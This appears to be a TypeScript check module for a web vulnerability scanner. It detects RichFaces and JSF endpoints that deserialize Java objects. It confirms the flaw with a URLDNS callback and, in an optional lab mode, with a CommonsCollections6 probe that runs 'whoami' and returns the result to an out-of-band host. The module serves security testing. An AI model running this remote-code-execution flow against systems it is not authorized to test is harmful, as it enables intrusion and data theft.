import { continueWith, defineCheck, done, Severity, type RuntimeContext } from "engine";

import { createOobProvider } from "../../services/oob";
import { pollEventsSince, type OobProviderFactory } from "../../services/oob/types";
import { highlightRequest } from "../../services/highlight";
import { keyStrategy } from "../../utils/key";
import { Tags } from "../tags";
import { decodeGzipJavaStream, decodeJavaStream } from "./codec";
import { buildCc6Probe, buildUrlDnsProbe, type RichFacesCandidate } from "./java-probes";
import { freshJsfState } from "./jsf";

type State = {
  candidates: RichFacesCandidate[];
  currentCandidateIndex: number;
  host: string;
};

function detectCandidates(context: RuntimeContext): RichFacesCandidate[] {
  const { request } = context.target;
  const path = request.getPath();
  const candidates: RichFacesCandidate[] = [];
  if (/\/DATA\//i.test(path) || /\/faces\/a4j_\d|\/a4j\/s\/|org\.(?:ajax4jsf|richfaces)\./i.test(path)) {
    candidates.push({ kind: "richfaces-data", location: { source: "path" } });
  }
  type SearchParams = {
    get(name: string): string | null;
    set(name: string, value: string): void;
    [Symbol.iterator](): IterableIterator<[string, string]>;
  };
  const sources: Array<{ source: "query" | "form"; params: SearchParams }> = [{ source: "query", params: new URLSearchParams(request.getQuery()) }];
  const contentType = request.getHeader("Content-Type")?.[0] ?? "";
  if (/^application\/x-www-form-urlencoded\b/i.test(contentType) && request.getBody()) {
    sources.push({ source: "form", params: new URLSearchParams(request.getBody()!.toText()) });
  }
  for (const { source, params } of sources) {
    const paired = decodeJavaStream(params.get("incluirUsuarioForm:_id247") ?? "") && decodeJavaStream(params.get("incluirUsuarioForm:_id250") ?? "");
    for (const [name, value] of params) {
      if (name.toLowerCase() === "jsf_tree_64" && decodeGzipJavaStream(value)) {
        candidates.push({ kind: "jsf-tree", location: { source, name } });
      } else if (decodeJavaStream(value)) {
        if (paired && name === "incluirUsuarioForm:_id250") continue;
        candidates.push({ kind: "java-stream", location: { source, name, ...(paired && name === "incluirUsuarioForm:_id247" ? { pairedName: "incluirUsuarioForm:_id250" } : {}) } });
      }
    }
  }
  return candidates;
}

function probeSpec(context: RuntimeContext, candidate: RichFacesCandidate, payload: string, freshBody?: string, cacheBuster?: string) {
  const { request } = context.target;
  const spec = request.toSpec();
  if (candidate.kind === "richfaces-data") {
    const beforeData = request.getPath().replace(/\/DATA\/.*$/i, "").replace(/\/$/, "");
    spec.setPath(`${beforeData}/DATA/${payload}`);
    const params = new URLSearchParams(request.getQuery());
    if (cacheBuster) params.set("rf", cacheBuster.split(".")[0]!);
    spec.setQuery(params.toString());
    return spec;
  }
  const location = candidate.location!;
  if (location.source === "query") {
    const params = new URLSearchParams(request.getQuery());
    params.set(location.name!, payload);
    spec.setQuery(params.toString());
  } else {
    const params = new URLSearchParams(freshBody ?? request.getBody()?.toText() ?? "");
    params.set(location.name!, payload);
    if (location.pairedName) params.set(location.pairedName, payload);
    spec.setBody(params.toString(), { updateContentLength: true });
  }
  spec.setHeader("X-Offensia-Probe", "richfaces");
  return spec;
}

function requiresFreshState(candidate: RichFacesCandidate, context: RuntimeContext): boolean {
  const body = context.target.request.getBody()?.toText() ?? "";
  return candidate.kind === "jsf-tree" && candidate.location?.source === "form" && context.target.request.getMethod().toUpperCase() === "POST" && body.includes("jsf_tree_64") && body.includes("jsf_state_64") && body.includes("jsf_viewid");
}

export function createRichFacesCheck(providerFactory: OobProviderFactory = createOobProvider) {
  return defineCheck<State>(({ step }) => {
    step("findCandidates", (state, context) => {
      const candidates = detectCandidates(context);
      if (candidates.length === 0) return done({ state });
      return continueWith({ nextStep: "healthCheck", state: { ...state, candidates, currentCandidateIndex: 0, host: "" } });
    });

    step("healthCheck", async (state, context) => {
      const provider = await providerFactory(context.config.motor!.oob);
      if (!(await provider.healthCheck(provider.zone))) return done({ state });
      return continueWith({ nextStep: "urlDnsProbe", state: { ...state, host: provider.createUniqueHost("richfaces", "richfaces") } });
    });

    step("urlDnsProbe", async (state, context) => {
      const candidate = state.candidates[state.currentCandidateIndex];
      if (!candidate) return done({ state });
      const provider = await providerFactory(context.config.motor!.oob);
      const freshBody = requiresFreshState(candidate, context) ? await freshJsfState(context) : undefined;
      if (requiresFreshState(candidate, context) && !freshBody) return done({ state });
      const probe = buildUrlDnsProbe(candidate, state.host);
      const { request } = await context.sdk.requests.send(probeSpec(context, candidate, probe.payload, freshBody, state.host));
      const zone = provider.zone;
      const events = await pollEventsSince(provider, context.config.motor!.oob, zone, Date.now() - 5000, (event) => event.hostname === state.host);
      if (events.length === 0) return done({ state });
      const finding = {
        name: `Java deserialization confirmed by OOB in ${candidate.kind}`,
        description: `The unique URLDNS callback ${state.host} confirms deserialization. This is not proof of RCE.\n\nRequest ID: ${request.getId()}`,
        severity: Severity.HIGH,
        validationStatus: "validated" as const,
        correlation: { requestID: request.getId(), locations: [] },
      };
      await highlightRequest({ sdk: context.sdk as never, request, checkID: "richfaces-deserialization", title: finding.name, validationStatus: "validated", color: "#f97316" });
      if (context.config.motor!.lab.enabled && context.config.motor!.lab.allowCommandProof) {
        return continueWith({ nextStep: "cc6Probe", state, findings: [finding] });
      }
      return done({ findings: [finding], state });
    });

    step("cc6Probe", async (state, context) => {
      const candidate = state.candidates[state.currentCandidateIndex]!;
      const provider = await providerFactory(context.config.motor!.oob);
      const zone = provider.zone;
      const markerHost = provider.createUniqueHost("rce", "richfaces");
      const probe = buildCc6Probe(candidate, markerHost, "whoami");
      const freshBody = requiresFreshState(candidate, context) ? await freshJsfState(context) : undefined;
      if (requiresFreshState(candidate, context) && !freshBody) return done({ state });
      const { request } = await context.sdk.requests.send(probeSpec(context, candidate, probe.payload, freshBody, markerHost));
      const events = await pollEventsSince(
        provider,
        context.config.motor!.oob,
        zone,
        Date.now() - 5000,
        (event) => event.hostname === markerHost || event.hostname === `whoami.${markerHost}`,
      );
      const marker = events.some((event) => event.hostname === markerHost);
      const output = events.some((event) => event.hostname === `whoami.${markerHost}`);
      if (!marker || !output) return done({ state });
      const finding = {
        name: `RCE confirmed by CC6 in ${candidate.kind}`,
        description: `The CC6 marker ${markerHost} and a sanitized whoami callback were observed, confirming command execution.\n\nRequest ID: ${request.getId()}`,
        severity: Severity.CRITICAL,
        validationStatus: "exploitable" as const,
        correlation: { requestID: request.getId(), locations: [] },
      };
      await highlightRequest({ sdk: context.sdk as never, request, checkID: "richfaces-rce", title: finding.name, validationStatus: "exploitable", color: "#dc2626" });
      return done({ findings: [finding], state });
    });

    return {
      metadata: {
        id: "richfaces-deserialization",
        name: "RichFaces and Java Deserialization",
        description: "Validates RichFaces /DATA/, JSF and Java streams with URLDNS and optional CC6 proof",
        type: "active",
        tags: [Tags.DESERIALIZATION, Tags.RCE],
        severities: [Severity.HIGH, Severity.CRITICAL],
        aggressivity: { minRequests: 2, maxRequests: 4 },
        requiredCapabilities: ["oob"],
      },
      dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
      initState: () => ({ candidates: [], currentCandidateIndex: 0, host: "" }),
      when: (target) => detectCandidates({ target } as RuntimeContext).length > 0,
    };
  });
}

export default createRichFacesCheck();
